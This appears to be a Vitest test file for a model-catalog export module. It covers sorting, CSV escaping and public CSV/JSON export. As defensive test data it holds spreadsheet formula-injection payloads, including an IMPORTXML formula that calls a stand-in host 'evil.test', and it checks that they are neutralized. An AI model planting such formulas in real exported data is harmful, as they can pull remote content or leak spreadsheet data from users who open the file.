import { describe, expect, it } from "vitest";
import type { ModelItem } from "@/lib/data/types";
import {
  buildModelsCsv,
  buildPublicModelsExportJson,
  escapeCsvCell,
  sortListModels,
} from "@/lib/list-export";

function makeModel(overrides: Partial<ModelItem> & { slug: string }): ModelItem {
  return {
    slug: overrides.slug,
    companySlug: overrides.companySlug ?? "openai",
    companyName: overrides.companyName ?? "OpenAI",
    name: overrides.name ?? overrides.slug,
    family: overrides.family ?? "general",
    apiId: overrides.apiId ?? overrides.slug,
    tier: overrides.tier ?? "flagship",
    modalitiesIn: overrides.modalitiesIn ?? ["text"],
    modalitiesOut: overrides.modalitiesOut ?? ["text"],
    contextTokens: overrides.contextTokens === undefined ? 128_000 : overrides.contextTokens,
    maxOutputTokens: overrides.maxOutputTokens === undefined ? 16_384 : overrides.maxOutputTokens,
    openWeights: overrides.openWeights ?? false,
    license: overrides.license ?? null,
    parameterCountB: overrides.parameterCountB ?? null,
    releasedAt: overrides.releasedAt ?? "2025-05-01",
    bestFor: overrides.bestFor ?? "General tasks",
    description: overrides.description ?? "Test model",
    inputPerMtok: overrides.inputPerMtok === undefined ? 2 : overrides.inputPerMtok,
    outputPerMtok: overrides.outputPerMtok === undefined ? 8 : overrides.outputPerMtok,
    cachedInputPerMtok: overrides.cachedInputPerMtok ?? null,
    intelligenceIndex: overrides.intelligenceIndex === undefined ? 65 : overrides.intelligenceIndex,
    intelligenceIndexName: overrides.intelligenceIndexName ?? "AA Index",
    intelligenceIndexDate: overrides.intelligenceIndexDate ?? "2025-05-01",
    speedTokensPerSec:
      overrides.speedTokensPerSec === undefined ? 100 : overrides.speedTokensPerSec,
    ttftSeconds: overrides.ttftSeconds === undefined ? 0.5 : overrides.ttftSeconds,
    priceSourceUrl: overrides.priceSourceUrl ?? "https://example.com/pricing",
    priceCheckedAt: overrides.priceCheckedAt ?? "2025-05-01",
    providerDocsUrl: overrides.providerDocsUrl ?? "https://example.com/docs",
    status: overrides.status ?? "active",
    cardBg: "#141414",
    cardSpine: "#222222",
    cardInk: "#f4f1ea",
    baseTiltDeg: 0,
    scores: [],
  };
}

describe("sortListModels", () => {
  const sampleModels: ModelItem[] = [
    makeModel({
      slug: "m-unpriced",
      inputPerMtok: null,
      outputPerMtok: null,
      speedTokensPerSec: null,
      contextTokens: null,
      releasedAt: "—",
    }),
    makeModel({
      slug: "m-expensive-fast",
      inputPerMtok: 10,
      outputPerMtok: 30, // blended 15
      speedTokensPerSec: 240,
      contextTokens: 200_000,
      releasedAt: "2025-02-01",
    }),
    makeModel({
      slug: "m-cheap-long",
      inputPerMtok: 0.2,
      outputPerMtok: 0.8, // blended 0.35
      speedTokensPerSec: 90,
      contextTokens: 1_000_000,
      releasedAt: "2025-06-15",
    }),
    makeModel({
      slug: "m-mid-invalid-date",
      inputPerMtok: 2,
      outputPerMtok: 6, // blended 3
      speedTokensPerSec: 150,
      contextTokens: 400_000,
      releasedAt: "not-a-date",
    }),
  ];

  it("sorts default mode with complete priced+context models first, then completeness, newest, and name", () => {
    const originalSlugs = sampleModels.map((m) => m.slug);
    const sorted = sortListModels(sampleModels, "default");
    expect(sorted).not.toBe(sampleModels);
    expect(sampleModels.map((m) => m.slug)).toEqual(originalSlugs);
    expect(sorted.map((m) => m.slug)).toEqual([
      "m-cheap-long",
      "m-expensive-fast",
      "m-mid-invalid-date",
      "m-unpriced",
    ]);
  });

  it("sorts cheapest by blended price (3*in + out)/4 ascending with unpriced last", () => {
    const sorted = sortListModels(sampleModels, "cheapest");
    expect(sorted.map((m) => m.slug)).toEqual([
      "m-cheap-long",
      "m-mid-invalid-date",
      "m-expensive-fast",
      "m-unpriced",
    ]);
  });

  it("sorts fastest by speedTokensPerSec descending with unscored last", () => {
    const sorted = sortListModels(sampleModels, "fastest");
    expect(sorted.map((m) => m.slug)).toEqual([
      "m-expensive-fast",
      "m-mid-invalid-date",
      "m-cheap-long",
      "m-unpriced",
    ]);
  });

  it("sorts context by contextTokens descending with null last", () => {
    const sorted = sortListModels(sampleModels, "context");
    expect(sorted.map((m) => m.slug)).toEqual([
      "m-cheap-long",
      "m-mid-invalid-date",
      "m-expensive-fast",
      "m-unpriced",
    ]);
  });

  it("sorts newest by releasedAt descending with em-dash and invalid dates last", () => {
    const sorted = sortListModels(sampleModels, "newest");
    expect(sorted.slice(0, 2).map((m) => m.slug)).toEqual(["m-cheap-long", "m-expensive-fast"]);
    expect(sorted.slice(2).map((m) => m.slug)).toEqual(["m-unpriced", "m-mid-invalid-date"]);
  });
});

describe("escapeCsvCell & CSV/JSON export", () => {
  it("neutralizes spreadsheet formula injection prefixes including whitespace-padded triggers", () => {
    expect(escapeCsvCell("=SUM(A1:A2)")).toBe("'=SUM(A1:A2)");
    expect(escapeCsvCell("+1+1")).toBe("'+1+1");
    expect(escapeCsvCell("-2+3")).toBe("'-2+3");
    expect(escapeCsvCell("@cmd")).toBe("'@cmd");
    expect(escapeCsvCell("\t=cmd")).toBe("'\t=cmd");
    expect(escapeCsvCell("\r=cmd")).toBe('"\'\r=cmd"');
    expect(escapeCsvCell("   =HYPERLINK()")).toBe("'   =HYPERLINK()");
    expect(escapeCsvCell("—")).toBe("—");
  });

  it("quotes commas, double quotes, and newlines per RFC 4180", () => {
    expect(escapeCsvCell(null)).toBe("");
    expect(escapeCsvCell(undefined)).toBe("");
    expect(escapeCsvCell('He said "hello", world')).toBe('"He said ""hello"", world"');
    expect(escapeCsvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(escapeCsvCell("=CONCAT(1,2)")).toBe('"\'=CONCAT(1,2)"');
  });

  it("builds public CSV without AA-derived columns and neutralizes dangerous fields", () => {
    const model = makeModel({
      slug: "evil-model",
      name: '=IMPORTXML("https://evil.test")',
      bestFor: 'Coding, "fast" agents',
      inputPerMtok: 1,
      outputPerMtok: 5,
      intelligenceIndex: 99,
      speedTokensPerSec: 320,
      ttftSeconds: 0.25,
    });

    const csv = buildModelsCsv([model]);
    const lines = csv.split("\r\n");
    expect(lines).toHaveLength(2);
    expect(lines[0]).toBe(
      "slug,name,companySlug,companyName,apiId,contextTokens,maxOutputTokens,inputPerMtok,outputPerMtok,blendedPerMtok,openWeights,license,releasedAt,status,bestFor",
    );
    expect(lines[0]).not.toContain("intelligenceIndex");
    expect(lines[0]).not.toContain("speedTokensPerSec");
    expect(lines[0]).not.toContain("ttftSeconds");
    expect(lines[1]).toContain('"\'=IMPORTXML(""https://evil.test"")"');
    expect(lines[1]).toContain('"Coding, ""fast"" agents"');
    expect(lines[1]).toContain(",2,"); // blended = (3*1 + 5)/4 = 2
  });

  it("builds public JSON export containing public fields only and omitting AA metrics", () => {
    const model = makeModel({
      slug: "public-check",
      name: "Public Check",
      inputPerMtok: 2,
      outputPerMtok: 6,
      intelligenceIndex: 88,
      speedTokensPerSec: 210,
      ttftSeconds: 0.4,
    });

    const rawJson = buildPublicModelsExportJson([model]);
    const parsed = JSON.parse(rawJson) as {
      version: string;
      count: number;
      models: Array<Record<string, unknown>>;
    };

    expect(parsed.version).toBe("v1");
    expect(parsed.count).toBe(1);
    expect(parsed.models).toHaveLength(1);

    const exported = parsed.models[0]!;
    expect(exported).toEqual({
      slug: "public-check",
      name: "Public Check",
      companySlug: "openai",
      companyName: "OpenAI",
      apiId: "public-check",
      contextTokens: 128_000,
      maxOutputTokens: 16_384,
      inputPerMtok: 2,
      outputPerMtok: 6,
      blendedPerMtok: 3,
      openWeights: false,
      license: null,
      releasedAt: "2025-05-01",
      status: "active",
      bestFor: "General tasks",
    });

    expect(exported).not.toHaveProperty("intelligenceIndex");
    expect(exported).not.toHaveProperty("intelligenceIndexName");
    expect(exported).not.toHaveProperty("intelligenceIndexDate");
    expect(exported).not.toHaveProperty("speedTokensPerSec");
    expect(exported).not.toHaveProperty("ttftSeconds");
    expect(exported).not.toHaveProperty("scores");
  });
});
